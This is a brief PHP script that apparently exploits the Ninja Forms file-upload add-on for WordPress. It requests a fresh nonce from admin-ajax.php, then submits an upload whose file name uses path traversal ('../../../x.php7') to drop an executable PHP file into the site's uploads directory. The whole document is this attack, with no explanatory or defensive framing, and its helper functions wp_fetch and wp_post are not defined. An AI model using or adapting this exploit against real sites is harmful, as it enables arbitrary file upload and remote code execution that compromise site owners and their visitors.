<?php
$ep = $base . "/wp-admin/admin-ajax.php";
$n = wp_fetch($ep, ["action" => "nf_fu_get_new_nonce", "field_id" => 9]);
$payload = ["action" => "nf_fu_upload", "nonce" => $n, "form_id" => 9, "field_id" => 9, "doc_pdf" => "../../../x.php7"];
wp_post($ep, $payload, "uploads/ninja-forms/tmp/x.php7");
